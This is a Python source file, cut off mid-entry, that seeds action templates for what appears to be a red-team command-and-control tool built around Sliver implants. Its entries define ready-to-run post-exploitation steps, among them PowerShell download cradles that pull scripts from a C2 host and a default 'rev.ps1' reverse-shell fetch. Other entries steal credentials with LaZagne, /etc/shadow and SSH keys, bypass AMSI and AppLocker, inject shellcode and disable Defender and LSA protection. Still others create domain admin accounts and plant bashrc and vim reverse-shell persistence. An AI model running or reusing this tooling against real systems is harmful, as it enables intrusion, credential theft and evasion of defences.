"""
Seed default action templates into the database.

To add a new action template, append a dict to DEFAULT_ACTIONS below.

Action template fields:
    id              Unique identifier (e.g. "win-collect-env", "linux-persist-ssh")
    name            Display name shown in the Operations UI
    group_name      Category group (e.g. "Collection", "Persistence", "Privilege Escalation")
    platform        Target OS: "windows" or "linux"
    description     Short description shown under the action name
    command_type    One of:
                      "execute"         - Run command directly (command = exe path, arguments = args list)
                      "upload_execute"  - Upload local file then execute (command = relative script path)
                      "powershell"      - Run via powershell.exe -EP Bypass (command = PS command string)
                      "python_module"   - Call a Python async function (command = "module.function_name")
    command         The executable, script path, PS command, or Python module path
    arguments       JSON-encoded list of arguments (or {} for python_module)
    requires_admin  Whether this action needs admin privileges on the target
    parameters      JSON-encoded list of parameter dicts for the UI form:
                      [{"name": "mode", "label": "Mode", "type": "select",
                        "options": ["basic", "extended"], "default": "extended"}]
                    Supported types: select, checkbox, textarea, password, number, text
                    Values are passed to the action via param__{action_id}__{param_name}

After adding entries here, restart the app and they'll be seeded automatically.
"""

import json
import logging
from ..core.database import get_db, execute_write

logger = logging.getLogger(__name__)

DEFAULT_ACTIONS = [
    # =============================================
    # Windows: Discovery
    # =============================================
    {
        "id": "win-discover-whoami",
        "name": "sa-whoami",
        "group_name": "Discovery",
        "platform": "windows",
        "description": "Current user, groups, and token privileges via sa-whoami BOF",
        "command_type": "python_module",
        "command": "execution.run_sa_whoami",
        "arguments": json.dumps({}),
        "requires_admin": False,
        "sort_order": 1,
        "parameters": json.dumps([]),
    },
    {
        "id": "win-discover-env",
        "name": "Collect Env Vars",
        "group_name": "Discovery",
        "platform": "windows",
        "description": "Collect environment variables via Sliver get_env",
        "command_type": "python_module",
        "command": "collection.collect_env_vars",
        "arguments": json.dumps({}),
        "requires_admin": False,
        "sort_order": 2,
        "parameters": json.dumps([]),
    },
    {
        "id": "win-discover-ps-history",
        "name": "Collect PS History",
        "group_name": "Discovery",
        "platform": "windows",
        "description": "Download PowerShell ConsoleHost_history.txt",
        "command_type": "python_module",
        "command": "collection.collect_ps_history",
        "arguments": json.dumps({}),
        "requires_admin": False,
        "sort_order": 3,
        "parameters": json.dumps([]),
    },
    {
        "id": "win-discover-files",
        "name": "Collect User Files",
        "group_name": "Discovery",
        "platform": "windows",
        "description": "Recursively collect interesting files from user directories",
        "command_type": "python_module",
        "command": "collection.collect_user_files",
        "arguments": json.dumps({}),
        "requires_admin": False,
        "sort_order": 4,
        "parameters": json.dumps([
            {"name": "max_file_size_mb", "label": "Max File Size (MB)", "type": "number", "default": "10"},
        ]),
    },
    {
        "id": "win-discover-root",
        "name": "Root Directory Listing",
        "group_name": "Discovery",
        "platform": "windows",
        "description": "List contents of C:\\ root directory",
        "command_type": "execute",
        "command": "cmd.exe",
        "arguments": json.dumps(["/c", "dir", "C:\\"]),
        "requires_admin": False,
        "sort_order": 5,
        "parameters": json.dumps([]),
    },
    {
        "id": "win-discover-ppl",
        "name": "Check PPL (RunAsPPL)",
        "group_name": "Discovery",
        "platform": "windows",
        "description": "Check if LSA Protection (PPL) is enabled via RunAsPPL registry key",
        "command_type": "powershell",
        "command": 'Get-ItemProperty "HKLM:\\SYSTEM\\CurrentControlSet\\Control\\Lsa" -Name "RunAsPPL" -ErrorAction SilentlyContinue | Select-Object -ExpandProperty RunAsPPL; if (-not $?) { Write-Output "RunAsPPL key not found (PPL likely disabled)" }',
        "arguments": json.dumps([]),
        "requires_admin": False,
        "sort_order": 6,
        "parameters": json.dumps([]),
    },
    {
        "id": "win-adpeas",
        "name": "adPEAS",
        "group_name": "Discovery",
        "platform": "windows",
        "description": "AD enumeration via adPEAS.ps1 PowerShell cradle",
        "command_type": "python_module",
        "command": "execution.run_adpeas_cradle",
        "arguments": json.dumps({}),
        "requires_admin": False,
        "sort_order": 6,
        "parameters": json.dumps([
            {
                "name": "cradle",
                "label": "Cradle",
                "type": "text",
                "default": "IEX(New-Object Net.WebClient).DownloadString('http://{c2_ip}/adPEAS.ps1');Invoke-adPEAS",
            },
        ]),
    },
    {
        "id": "win-adpeas-sharpsh",
        "name": "adPEAS (sharpsh)",
        "group_name": "Discovery",
        "platform": "windows",
        "description": "AD enumeration via adPEAS.ps1 through sharpsh (AMSI/CLM bypass)",
        "command_type": "python_module",
        "command": "adpeas.run_adpeas",
        "arguments": json.dumps({}),
        "requires_admin": False,
        "sort_order": 7,
        "parameters": json.dumps([
            {
                "name": "script_url",
                "label": "adPEAS.ps1 URL",
                "type": "text",
                "default": "http://{c2_ip}/adPEAS.ps1",
            },
        ]),
    },
    {
        "id": "win-discover-lazagne",
        "name": "Run LaZagne",
        "group_name": "Discovery",
        "platform": "windows",
        "description": "Upload and execute LaZagne for credential recovery, then remove binary",
        "command_type": "python_module",
        "command": "collection.run_lazagne",
        "arguments": json.dumps({}),
        "requires_admin": False,
        "sort_order": 8,
        "parameters": json.dumps([
            {"name": "filepath", "label": "Binary Path", "type": "text", "default": "{scripts_dir}"},
            {"name": "arguments", "label": "Arguments", "type": "text", "default": "all"},
        ]),
    },
    {
        "id": "win-discover-snaffler",
        "name": "Snaffler",
        "group_name": "Discovery",
        "platform": "windows",
        "description": "File share and credential hunting via Snaffler execute-assembly",
        "command_type": "python_module",
        "command": "execution.run_snaffler",
        "arguments": json.dumps({}),
        "requires_admin": False,
        "sort_order": 9,
        "parameters": json.dumps([
            {"name": "filepath", "label": "Binary Path", "type": "text", "default": "{scripts_dir}"},
            {"name": "arguments", "label": "Arguments", "type": "text", "default": "-s"},
        ]),
    },
    {
        "id": "win-discover-group3r",
        "name": "Group3r",
        "group_name": "Discovery",
        "platform": "windows",
        "description": "Group Policy enumeration via Group3r execute-assembly",
        "command_type": "python_module",
        "command": "execution.run_group3r",
        "arguments": json.dumps({}),
        "requires_admin": False,
        "sort_order": 10,
        "parameters": json.dumps([
            {"name": "filepath", "label": "Binary Path", "type": "text", "default": "{scripts_dir}"},
            {"name": "arguments", "label": "Arguments", "type": "text", "default": "-s -w -a 3"},
        ]),
    },
    {
        "id": "win-discover-sharphound",
        "name": "SharpHound",
        "group_name": "Discovery",
        "platform": "windows",
        "description": "BloodHound collection via SharpHound execute-assembly (downloads zip)",
        "command_type": "python_module",
        "command": "execution.run_sharphound",
        "arguments": json.dumps({}),
        "requires_admin": False,
        "sort_order": 11,
        "parameters": json.dumps([
            {"name": "filepath", "label": "Binary Path", "type": "text", "default": "{scripts_dir}"},
            {"name": "arguments", "label": "Arguments", "type": "text", "default": "-C all --searchforest"},
        ]),
    },
    {
        "id": "win-discover-get-ticket",
        "name": "Get Ticket",
        "group_name": "Discovery",
        "platform": "windows",
        "description": "Request delegation TGT via Rubeus tgtdeleg, convert to ccache",
        "command_type": "python_module",
        "command": "execution.run_get_ticket",
        "arguments": json.dumps({}),
        "requires_admin": False,
        "sort_order": 12,
        "parameters": json.dumps([
            {"name": "arguments", "label": "Rubeus Arguments", "type": "text", "default": "tgtdeleg /nowrap"},
        ]),
    },
    {
        "id": "win-discover-seatbelt",
        "name": "Seatbelt",
        "group_name": "Discovery",
        "platform": "windows",
        "description": "Run Seatbelt for host situational awareness and security auditing",
        "command_type": "python_module",
        "command": "execution.run_seatbelt",
        "arguments": json.dumps({}),
        "requires_admin": False,
        "sort_order": 13,
        "parameters": json.dumps([
            {"name": "system_info", "label": "System Info (-group=system -q)", "type": "checkbox", "default": False},
            {"name": "user_info", "label": "User Info (-group=user -q)", "type": "checkbox", "default": False},
            {
                "name": "interesting",
                "label": "Interesting (ScheduledTasks PowerShellEvents LogonEvents ExplicitLogonEvents -q)",
                "type": "checkbox",
                "default": False,
            },
            {"name": "all_checks", "label": "All (-group=all)", "type": "checkbox", "default": False},
        ]),
    },
    {
        "id": "win-discover-winpeas-v4",
        "name": "Run WinPEAS",
        "group_name": "Discovery",
        "platform": "windows",
        "description": "Execute WinPEAS for collection-focused enumeration",
        "command_type": "python_module",
        "command": "collection.run_winpeas",
        "arguments": json.dumps({}),
        "requires_admin": True,
        "sort_order": 14,
        "parameters": json.dumps([
            {
                "name": "exec_method",
                "label": "Execution Method",
                "type": "select",
                "options": ["execute-assembly", "execute-shellcode"],
                "default": "execute-assembly",
            },
            {
                "name": "arguments",
                "label": "Checks (space-separated, empty = all)",
                "type": "text",
                "default": "windowscreds filesinfo browserinfo",
            },
            {
                "name": "fileanalysis",
                "label": "Include File Analysis (slow, runs separately with 30min timeout)",
                "type": "checkbox",
                "default": False,
            },
            {"name": "filepath", "label": "Binary Path", "type": "text", "default": "{scripts_dir}"},
        ]),
    },
    # =============================================
    # Windows: Execution
    # =============================================
    {
        "id": "win-exec-assembly",
        "name": "Execute Assembly",
        "group_name": "Execution",
        "platform": "windows",
        "description": "Execute a .NET assembly in a sacrificial process",
        "command_type": "python_module",
        "command": "execution.run_generic_assembly",
        "arguments": json.dumps({}),
        "requires_admin": False,
        "sort_order": 1,
        "parameters": json.dumps([
            {"name": "filepath", "label": "Assembly Path", "type": "text", "default": "{scripts_dir}"},
            {"name": "arguments", "label": "Arguments", "type": "text", "default": ""},
        ]),
    },
    {
        "id": "win-exec-shellcode",
        "name": "Execute Shellcode",
        "group_name": "Execution",
        "platform": "windows",
        "description": "Inject and execute raw shellcode in a target process",
        "command_type": "python_module",
        "command": "execution.run_generic_shellcode",
        "arguments": json.dumps({}),
        "requires_admin": False,
        "sort_order": 2,
        "parameters": json.dumps([
            {"name": "filepath", "label": "Shellcode Path", "type": "text", "default": "{scripts_dir}"},
        ]),
    },
    {
        "id": "win-exec-execute",
        "name": "Execute",
        "group_name": "Execution",
        "platform": "windows",
        "description": "Execute a process with arguments (uses execute method with PPID spoofing)",
        "command_type": "python_module",
        "command": "execution.run_generic_execute",
        "arguments": json.dumps({}),
        "requires_admin": False,
        "sort_order": 3,
        "parameters": json.dumps([
            {"name": "process", "label": "Process", "type": "text", "default": "powershell.exe"},
            {"name": "arguments", "label": "Arguments", "type": "text", "default": ""},
        ]),
    },
    {
        "id": "win-exec-sideload",
        "name": "Sideload",
        "group_name": "Execution",
        "platform": "windows",
        "description": "Sideload a shared library (DLL) in a sacrificial process",
        "command_type": "python_module",
        "command": "execution.run_generic_sideload",
        "arguments": json.dumps({}),
        "requires_admin": False,
        "sort_order": 4,
        "parameters": json.dumps([
            {"name": "filepath", "label": "DLL Path", "type": "text", "default": "{scripts_dir}"},
            {"name": "arguments", "label": "Arguments", "type": "text", "default": ""},
            {"name": "entry_point", "label": "Entry Point", "type": "text", "default": ""},
        ]),
    },
    {
        "id": "win-exec-hollow",
        "name": "Hollow",
        "group_name": "Execution",
        "platform": "windows",
        "description": "EarlyBird process hollowing — inject shellcode into a hollowed process",
        "command_type": "python_module",
        "command": "execution.run_hollow",
        "arguments": json.dumps({}),
        "requires_admin": False,
        "sort_order": 5,
        "parameters": json.dumps([
            {"name": "process", "label": "Process to Hollow", "type": "text", "default": "WerFault.exe"},
            {"name": "shellcode_path", "label": "Shellcode Path", "type": "text", "default": "{scripts_dir}"},
        ]),
    },
    {
        "id": "win-exec-installutil-bypass",
        "name": "AppLocker/CLM Bypass",
        "group_name": "Execution",
        "platform": "windows",
        "description": "Upload a .NET binary to C:\\Windows\\Tasks and execute via InstallUtil /U bypass (CLM/AppLocker evasion)",
        "command_type": "python_module",
        "command": "execution.run_installutil_bypass",
        "arguments": json.dumps({}),
        "requires_admin": False,
        "sort_order": 6,
        "parameters": json.dumps([
            {"name": "filepath", "label": "Binary Path (.exe)", "type": "text", "default": "{scripts_dir}"},
        ]),
    },
    {
        "id": "win-discover-mssqland",
        "name": "MSSQLand",
        "group_name": "Execution",
        "platform": "windows",
        "description": "MSSQL enumeration and exploitation via MSSQLand",
        "command_type": "python_module",
        "command": "execution.run_mssqland",
        "arguments": json.dumps({}),
        "requires_admin": False,
        "sort_order": 7,
        "parameters": json.dumps([
            {"name": "filepath", "label": "Binary Path", "type": "text", "default": "{scripts_dir}"},
            {"name": "target", "label": "Target Hostname", "type": "text", "default": ""},
            {
                "name": "auth_method",
                "label": "Auth Method",
                "type": "select",
                "options": ["token", "domain", "local", "entraid", "azure"],
                "default": "token",
            },
            {
                "name": "auth_user", "label": "Username", "type": "text", "default": "",
                "show_if": {"auth_method": ["local", "entraid", "azure", "domain"]},
            },
            {
                "name": "auth_password", "label": "Password", "type": "text", "default": "",
                "show_if": {"auth_method": ["local", "entraid", "azure", "domain"]},
            },
            {
                "name": "auth_domain", "label": "Domain", "type": "text", "default": "",
                "show_if": {"auth_method": ["domain"]},
            },
            {
                "name": "links", "label": "Links", "type": "text", "default": "",
                "hint": "hostname1[:user],host2",
            },
            {
                "name": "mssql_action",
                "label": "Action",
                "type": "select",
                "options": ["whoami", "users", "links", "linkmap", "impersonate", "exec", "ole", "pwsh", "pwshdl", "search", "rpc", "other"],
                "default": "whoami",
            },
            {
                "name": "action_args", "label": "Action Arguments", "type": "text", "default": "",
                "show_if": {"mssql_action": ["exec", "ole", "pwsh", "pwshdl", "search", "rpc"]},
                "dynamic_default": {
                    "exec": "whoami",
                    "ole": "whoami",
                    "pwsh": "get-childitem",
                    "pwshdl": "http://{c2_ip}/rev.ps1",
                    "search": "pass",
                    "rpc": "",
                },
                "placeholder": {"rpc": "add sql01"},
            },
            {
                "name": "other_action", "label": "Custom Action", "type": "text", "default": "",
                "show_if": {"mssql_action": ["other"]},
                "hint": "e.g. read C:\\Windows\\System32\\drivers\\etc\\hosts",
            },
            {"name": "quiet", "label": "Quiet", "type": "checkbox", "default": True},
            {"name": "debug", "label": "Debug", "type": "checkbox", "default": False},
        ]),
    },
    {
        "id": "win-exec-impersonate",
        "name": "Impersonate Token",
        "group_name": "Execution",
        "platform": "windows",
        "description": "Impersonate a user token — subsequent commands run as the target user",
        "command_type": "python_module",
        "command": "execution.run_impersonate",
        "arguments": json.dumps({}),
        "requires_admin": True,
        "sort_order": 8,
        "parameters": json.dumps([
            {"name": "username", "label": "Username (HOSTNAME\\User or DOMAIN\\User)", "type": "text", "default": ""},
        ]),
    },
    # =============================================
    # Windows: Persistence
    # =============================================
    {
        "id": "win-persist-ligolo",
        "name": "Deploy Ligolo",
        "group_name": "Persistence",
        "platform": "windows",
        "description": "Upload and execute a Ligolo agent on the target",
        "command_type": "python_module",
        "command": "callback.deploy_ligolo",
        "arguments": json.dumps({}),
        "requires_admin": False,
        "sort_order": 1,
        "parameters": json.dumps([
            {
                "name": "exec_method",
                "label": "Execution Method",
                "type": "select",
                "options": ["sideload", "upload-execute"],
                "default": "sideload",
            },
            {"name": "filepath", "label": "Agent Path", "type": "text", "default": "{scripts_dir}"},
            {"name": "insecure", "label": "Insecure (skip TLS verify)", "type": "checkbox", "default": False},
        ]),
    },
    {
        "id": "win-persist-ssh",
        "name": "Add SSH Key",
        "group_name": "Persistence",
        "platform": "windows",
        "description": "Inject SSH public key into authorized_keys",
        "command_type": "python_module",
        "command": "persistence.run_persistence",
        "arguments": json.dumps({}),
        "requires_admin": False,
        "sort_order": 2,
        "parameters": json.dumps([
            {"name": "ssh_public_key", "label": "SSH Public Key", "type": "textarea", "default": ""},
        ]),
    },
    {
        "id": "win-persist-elevate",
        "name": "Elevate Session User",
        "group_name": "Persistence",
        "platform": "windows",
        "description": "Add session user to Administrators, Remote Desktop Users, and Remote Management Users",
        "command_type": "python_module",
        "command": "persistence.run_persistence",
        "arguments": json.dumps({}),
        "requires_admin": True,
        "sort_order": 3,
        "parameters": json.dumps([]),
    },
    {
        "id": "win-persist-admin",
        "name": "Create Admin User",
        "group_name": "Persistence",
        "platform": "windows",
        "description": "Create local admin user and add to Administrators, RDP, and WinRM groups",
        "command_type": "python_module",
        "command": "persistence.run_persistence",
        "arguments": json.dumps({}),
        "requires_admin": True,
        "sort_order": 4,
        "parameters": json.dumps([
            {"name": "admin_username", "label": "Username", "type": "text", "default": "svc_admin"},
            {"name": "admin_password", "label": "Password", "type": "password", "default": "Passw0rd!"},
        ]),
    },
    {
        "id": "win-persist-domain-admin",
        "name": "Create Domain Admin",
        "group_name": "Persistence",
        "platform": "windows",
        "description": "Create domain user and add to Domain Admins, Enterprise Admins, and local Administrators",
        "command_type": "python_module",
        "command": "persistence.run_persistence",
        "arguments": json.dumps({}),
        "requires_admin": True,
        "sort_order": 5,
        "parameters": json.dumps([
            {"name": "admin_username", "label": "Username", "type": "text", "default": "svc_admin"},
            {"name": "admin_password", "label": "Password", "type": "password", "default": "Passw0rd!"},
        ]),
    },
    {
        "id": "win-persist-rdp",
        "name": "Enable RDP",
        "group_name": "Persistence",
        "platform": "windows",
        "description": "Enable Remote Desktop and open firewall port 3389",
        "command_type": "python_module",
        "command": "execution.run_enable_rdp",
        "arguments": json.dumps({}),
        "requires_admin": True,
        "sort_order": 6,
        "parameters": json.dumps([
            {
                "name": "restricted_admin",
                "label": "Enable Restricted Admin (pass-the-hash over RDP)",
                "type": "checkbox",
                "default": False,
            },
        ]),
    },
    {
        "id": "win-persist-winrm",
        "name": "Enable WinRM",
        "group_name": "Persistence",
        "platform": "windows",
        "description": "Enable WinRM via sharpsh (Enable-PSRemoting -Force)",
        "command_type": "python_module",
        "command": "execution.run_enable_winrm",
        "arguments": json.dumps({}),
        "requires_admin": True,
        "sort_order": 7,
        "parameters": json.dumps([]),
    },
    {
        "id": "win-persist-disable-defender",
        "name": "Disable Defender",
        "group_name": "Persistence",
        "platform": "windows",
        "description": "Remove Defender definitions, disable real-time/behavior monitoring via registry, Set-MpPreference, and disable firewall",
        "command_type": "python_module",
        "command": "execution.run_disable_defender",
        "arguments": json.dumps({}),
        "requires_admin": True,
        "sort_order": 8,
        "parameters": json.dumps([]),
    },
    {
        "id": "win-persist-openssh",
        "name": "Enable OpenSSH",
        "group_name": "Persistence",
        "platform": "windows",
        "description": "Install and enable OpenSSH server service",
        "command_type": "python_module",
        "command": "persistence.run_persistence",
        "arguments": json.dumps({}),
        "requires_admin": True,
        "sort_order": 9,
        "parameters": json.dumps([]),
    },
    # =============================================
    # Windows: Privilege Escalation
    # =============================================
    {
        "id": "win-privesc-sysinfo",
        "name": "Collect systeminfo",
        "group_name": "Privilege Escalation",
        "platform": "windows",
        "description": "Collect systeminfo output for wes-ng analysis",
        "command_type": "execute",
        "command": "systeminfo.exe",
        "arguments": json.dumps([]),
        "requires_admin": False,
        "sort_order": 1,
        "parameters": json.dumps([]),
    },
    {
        "id": "win-privesc-service",
        "name": "Service Binary Hijack",
        "group_name": "Privilege Escalation",
        "platform": "windows",
        "description": "Add current user to Administrators by hijacking a service binary path",
        "command_type": "python_module",
        "command": "execution.run_service_privesc",
        "arguments": json.dumps({}),
        "requires_admin": False,
        "sort_order": 2,
        "parameters": json.dumps([
            {
                "name": "service_name",
                "label": "Service Name",
                "type": "text",
                "default": "SNMPTRAP",
            },
            {
                "name": "bin_path",
                "label": "binPath command",
                "type": "text",
                "default": "",
                "placeholder": "net localgroup Administrators {user} /add",
            },
        ]),
    },
    {
        "id": "win-privesc-sharpup",
        "name": "SharpUp",
        "group_name": "Privilege Escalation",
        "platform": "windows",
        "description": "Run SharpUp to find privilege escalation vectors",
        "command_type": "python_module",
        "command": "execution.run_sharpup",
        "arguments": json.dumps({}),
        "requires_admin": False,
        "sort_order": 3,
        "parameters": json.dumps([
            {
                "name": "arguments",
                "label": "Arguments",
                "type": "text",
                "default": "audit",
            },
        ]),
    },
    {
        "id": "win-privesc-check",
        "name": "PrivescCheck",
        "group_name": "Privilege Escalation",
        "platform": "windows",
        "description": "Run PrivescCheck.ps1 via PowerShell cradle with HTML report",
        "command_type": "python_module",
        "command": "execution.run_privesccheck",
        "arguments": json.dumps({}),
        "requires_admin": False,
        "sort_order": 4,
        "parameters": json.dumps([
            {
                "name": "cradle",
                "label": "Cradle",
                "type": "text",
                "default": "IEX (New-Object Net.WebClient).DownloadString('http://{c2_ip}/PrivescCheck.ps1')",
            },
            {"name": "standard", "label": "Standard (-Extended)", "type": "checkbox", "default": False},
            {"name": "heavy", "label": "Heavy (-Extended -Risky -Audit -Experimental)", "type": "checkbox", "default": False},
        ]),
    },
    {
        "id": "win-privesc-check-sharpsh",
        "name": "PrivescCheck (sharpsh)",
        "group_name": "Privilege Escalation",
        "platform": "windows",
        "description": "Run PrivescCheck.ps1 via sharpsh (AMSI/CLM bypass, in-memory)",
        "command_type": "python_module",
        "command": "execution.run_privesccheck_sharpsh",
        "arguments": json.dumps({}),
        "requires_admin": False,
        "sort_order": 5,
        "parameters": json.dumps([
            {
                "name": "script_url",
                "label": "PrivescCheck.ps1 URL",
                "type": "text",
                "default": "http://{c2_ip}/PrivescCheck.ps1",
            },
            {"name": "standard", "label": "Standard (-Extended)", "type": "checkbox", "default": False},
            {"name": "heavy", "label": "Heavy (-Extended -Risky -Audit -Experimental)", "type": "checkbox", "default": False},
        ]),
    },
    {
        "id": "win-privesc-winpeas-v4",
        "name": "Run WinPEAS",
        "group_name": "Privilege Escalation",
        "platform": "windows",
        "description": "Execute WinPEAS for full privilege escalation enumeration",
        "command_type": "python_module",
        "command": "collection.run_winpeas",
        "arguments": json.dumps({}),
        "requires_admin": False,
        "sort_order": 6,
        "parameters": json.dumps([
            {
                "name": "exec_method",
                "label": "Execution Method",
                "type": "select",
                "options": ["execute-assembly", "execute-shellcode"],
                "default": "execute-assembly",
            },
            {
                "name": "arguments",
                "label": "Checks (space-separated, empty = all)",
                "type": "text",
                "default": "",
            },
            {
                "name": "fileanalysis",
                "label": "Include File Analysis (slow, runs separately with 30min timeout)",
                "type": "checkbox",
                "default": False,
            },
            {"name": "filepath", "label": "Binary Path", "type": "text", "default": "{scripts_dir}"},
        ]),
    },
    {
        "id": "win-privesc-disable-ppl",
        "name": "Disable PPL (mimikatz)",
        "group_name": "Privilege Escalation",
        "platform": "windows",
        "description": "Disable LSA Protection (PPL) via mimidrv.sys + mimikatz",
        "command_type": "python_module",
        "command": "execution.run_disable_ppl",
        "arguments": json.dumps({}),
        "requires_admin": True,
        "sort_order": 7,
        "parameters": json.dumps([
            {
                "name": "mode",
                "label": "Method",
                "type": "select",
                "options": ["extension", "manual"],
                "default": "extension",
                "hint": "extension: execute-assembly mimikatz with driver commands. manual: sc create/start driver + sideload mimikatz.",
            },
            {
                "name": "mimidrv_path",
                "label": "mimidrv.sys Path",
                "type": "text",
                "default": "{scripts_dir}",
            },
            {
                "name": "mimikatz_path",
                "label": "mimikatz.exe Path",
                "type": "text",
                "default": "{scripts_dir}",
                "show_if": {"mode": ["manual"]},
            },
        ]),
    },
    # =============================================
    # Linux: Discovery
    # =============================================
    {
        "id": "linux-discover-history",
        "name": "Collect Shell History",
        "group_name": "Discovery",
        "platform": "linux",
        "description": "Download .bash_history and .zsh_history",
        "command_type": "execute",
        "command": "/bin/sh",
        "arguments": json.dumps(["-c", "cat $HOME/.bash_history $HOME/.zsh_history 2>/dev/null || true"]),
        "requires_admin": False,
        "sort_order": 1,
        "parameters": json.dumps([]),
    },
    {
        "id": "linux-discover-env",
        "name": "Collect Env Vars",
        "group_name": "Discovery",
        "platform": "linux",
        "description": "Collect environment variables",
        "command_type": "execute",
        "command": "/usr/bin/env",
        "arguments": json.dumps([]),
        "requires_admin": False,
        "sort_order": 2,
        "parameters": json.dumps([]),
    },
    {
        "id": "linux-discover-files",
        "name": "Collect Interesting Files",
        "group_name": "Discovery",
        "platform": "linux",
        "description": "Recursively collect histories, configs, SSH keys, creds from /home and /root",
        "command_type": "python_module",
        "command": "linux_collection.collect_interesting_files",
        "arguments": json.dumps({}),
        "requires_admin": False,
        "sort_order": 3,
        "parameters": json.dumps([
            {"name": "max_file_size_mb", "label": "Max File Size (MB)", "type": "number", "default": "10"},
        ]),
    },
    {
        "id": "linux-discover-tools",
        "name": "Tool Checks",
        "group_name": "Discovery",
        "platform": "linux",
        "description": "Check for installed tools: ansible, artifactory, docker, kubectl",
        "command_type": "python_module",
        "command": "linux_collection.collect_tool_checks",
        "arguments": json.dumps({}),
        "requires_admin": False,
        "sort_order": 4,
        "parameters": json.dumps([]),
    },
    {
        "id": "linux-discover-shadow",
        "name": "Collect /etc/shadow",
        "group_name": "Discovery",
        "platform": "linux",
        "description": "Download /etc/shadow for offline cracking (requires root)",
        "command_type": "python_module",
        "command": "linux_collection.collect_shadow",
        "arguments": json.dumps({}),
        "requires_admin": True,
        "sort_order": 5,
        "parameters": json.dumps([]),
    },
    # =============================================
    # Linux: Execution
    # =============================================
    {
        "id": "linux-exec-shellcode",
        "name": "Execute Shellcode",
        "group_name": "Execution",
        "platform": "linux",
        "description": "Inject and execute raw shellcode in a target process",
        "command_type": "python_module",
        "command": "execution.run_generic_shellcode",
        "arguments": json.dumps({}),
        "requires_admin": False,
        "sort_order": 1,
        "parameters": json.dumps([
            {"name": "filepath", "label": "Shellcode Path", "type": "text", "default": "{scripts_dir}"},
        ]),
    },
    {
        "id": "linux-exec-execute",
        "name": "Execute",
        "group_name": "Execution",
        "platform": "linux",
        "description": "Execute a process with arguments",
        "command_type": "python_module",
        "command": "execution.run_generic_execute",
        "arguments": json.dumps({}),
        "requires_admin": False,
        "sort_order": 2,
        "parameters": json.dumps([
            {"name": "process", "label": "Process", "type": "text", "default": "/bin/sh"},
            {"name": "arguments", "label": "Arguments", "type": "text", "default": ""},
        ]),
    },
    {
        "id": "linux-exec-sideload",
        "name": "Sideload",
        "group_name": "Execution",
        "platform": "linux",
        "description": "Sideload a shared library (.so) in a sacrificial process",
        "command_type": "python_module",
        "command": "execution.run_generic_sideload",
        "arguments": json.dumps({}),
        "requires_admin": False,
        "sort_order": 3,
        "parameters": json.dumps([
            {"name": "filepath", "label": "Shared Library Path", "type": "text", "default": "{scripts_dir}"},
            {"name": "arguments", "label": "Arguments", "type": "text", "default": ""},
            {"name": "entry_point", "label": "Entry Point", "type": "text", "default": ""},
        ]),
    },
    # =============================================
    # Linux: Privilege Escalation
    # =============================================
    {
        "id": "linux-privesc-linpeas",
        "name": "LinPEAS",
        "group_name": "Privilege Escalation",
        "platform": "linux",
        "description": "Upload and execute LinPEAS for privilege escalation enumeration (20min timeout)",
        "command_type": "python_module",
        "command": "linux_privesc.run_linpeas",
        "arguments": json.dumps({}),
        "requires_admin": False,
        "sort_order": 1,
        "parameters": json.dumps([
            {"name": "filepath", "label": "Script Path", "type": "text", "default": "{scripts_dir}"},
            {"name": "all_checks", "label": "All (-a, thorough enumeration)", "type": "checkbox", "default": True},
            {
                "name": "password",
                "label": "Password for authenticated user",
                "type": "text",
                "default": "",
                "show_if": {"all_checks": ["on"]},
            },
        ]),
    },
    {
        "id": "linux-privesc-pspy",
        "name": "pspy",
        "group_name": "Privilege Escalation",
        "platform": "linux",
        "description": "Upload and run pspy for process and filesystem monitoring",
        "command_type": "python_module",
        "command": "linux_privesc.run_pspy",
        "arguments": json.dumps({}),
        "requires_admin": False,
        "sort_order": 2,
        "parameters": json.dumps([
            {"name": "filepath", "label": "Binary Path", "type": "text", "default": "{scripts_dir}"},
            {"name": "duration", "label": "Duration (seconds per mode)", "type": "number", "default": "30"},
        ]),
    },
    # =============================================
    # Linux: Persistence
    # =============================================
    {
        "id": "linux-persist-ligolo",
        "name": "Deploy Ligolo",
        "group_name": "Persistence",
        "platform": "linux",
        "description": "Upload and execute a Ligolo agent on the target",
        "command_type": "python_module",
        "command": "callback.deploy_ligolo",
        "arguments": json.dumps({}),
        "requires_admin": False,
        "sort_order": 0,
        "parameters": json.dumps([
            {"name": "filepath", "label": "Agent Path", "type": "text", "default": "{scripts_dir}"},
            {"name": "insecure", "label": "Insecure (skip TLS verify)", "type": "checkbox", "default": False},
        ]),
    },
    {
        "id": "linux-persist-ssh",
        "name": "Add SSH Key",
        "group_name": "Persistence",
        "platform": "linux",
        "description": "Add SSH public key to authorized_keys (root or user)",
        "command_type": "python_module",
        "command": "linux_persistence.run_linux_persistence",
        "arguments": json.dumps({}),
        "requires_admin": False,
        "sort_order": 1,
        "parameters": json.dumps([
            {"name": "ssh_key", "label": "SSH Public Key", "type": "textarea", "default": ""},
        ]),
    },
    {
        "id": "linux-persist-rc",
        "name": "Shell RC Persistence",
        "group_name": "Persistence",
        "platform": "linux",
        "description": "Add a command to .bashrc and .zshrc for shell startup persistence",
        "command_type": "python_module",
        "command": "linux_persistence.run_linux_persistence",
        "arguments": json.dumps({}),
        "requires_admin": False,
        "sort_order": 2,
        "parameters": json.dumps([
            {
                "name": "command",
                "label": "Command",
                "type": "text",
                "default": "",
                "hint": "e.g. /path/to/agent &",
            },
        ]),
    },
    {
        "id": "linux-persist-vim",
        "name": "Vim Persistence",
        "group_name": "Persistence",
        "platform": "linux",
        "description": "Create vim plugin that executes a script on vim startup",
        "command_type": "python_module",
        "command": "linux_persistence.run_linux_persistence",
        "arguments": json.dumps({}),
        "requires_admin": False,
        "sort_order": 3,
        "parameters": json.dumps([
            {
                "name": "script_content",
                "label": "Plugin Script Content (empty = default reverse shell reconnect)",
                "type": "textarea",
                "default": "",
            },
        ]),
    },
    {
        "id": "linux-persist-sudo-alias",
        "name": "Sudo Alias",
        "group_name": "Persistence",
        "platform": "linux",
        "description": "Add 'alias sudo=\"sudo -E\"' to .bashrc (preserves env on sudo)",
        "command_type": "python_module",
        "command": "linux_persistence.run_linux_persistence",
        "arguments": json.dumps({}),
        "requires_admin": False,
        "sort_order": 4,
        "parameters": json.dumps([]),
    },
    {
        "id": "linux-persist-ssh-mux",
        "name": "SSH Multiplexing",
        "group_name": "Persistence",
        "platform": "linux",
        "description": "Add SSH ControlMaster auto config for connection persistence",
        "command_type": "python_module",
        "command": "linux_persistence.run_linux_persistence",
        "arguments": json.dumps({}),
        "requires_admin": False,
        "sort_order": 5,
        "parameters": json.dumps([]),
    },
    {
        "id": "linux-persist-suid",
        "name": "SUID Backdoor",
        "group_name": "Persistence",
        "platform": "linux",
